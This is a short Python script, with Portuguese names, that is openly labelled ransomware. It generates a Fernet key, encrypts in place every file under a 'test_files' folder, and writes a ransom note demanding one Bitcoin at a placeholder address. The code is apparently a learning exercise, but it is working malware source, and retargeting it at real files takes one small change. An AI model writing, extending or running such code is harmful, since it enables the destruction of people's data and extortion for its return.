from cryptography.fernet import Fernet
import os

def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)

def carregar_chave():
    return open("chave.key", "rb").read()

def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_criptografados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_criptografados)

def encontrar_arquivos(diretorio):
    arquivos_para_criptografar = []
    for raiz, __, arquivos in os.walk(diretorio):
        for arquivo in arquivos:
            caminho = os.path.join(raiz, arquivo)
            if caminho != "ransoware.py" and not caminho.endswith(".key"):
                arquivos_para_criptografar.append(caminho)
    return arquivos_para_criptografar

def mensagem_resgate():
    with open("ME LEIA.txt", "w") as file:
        file.write("Seus arquivos foram criptografados!\n Para recuperá-los, envie 1 Bitcoin para o endereço XXXXXX e nos envie o comprovante!\n ")
        file.write("Sem o pagamento, seus arquivos serão perdidos para sempre!\n")
        file.write("Após o pagamento, enviaremos a chave de descriptografia.\n")

def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos  = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    mensagem_resgate()
print("Ransomware executado com sucesso!")

if __name__ == "__main__":
    main()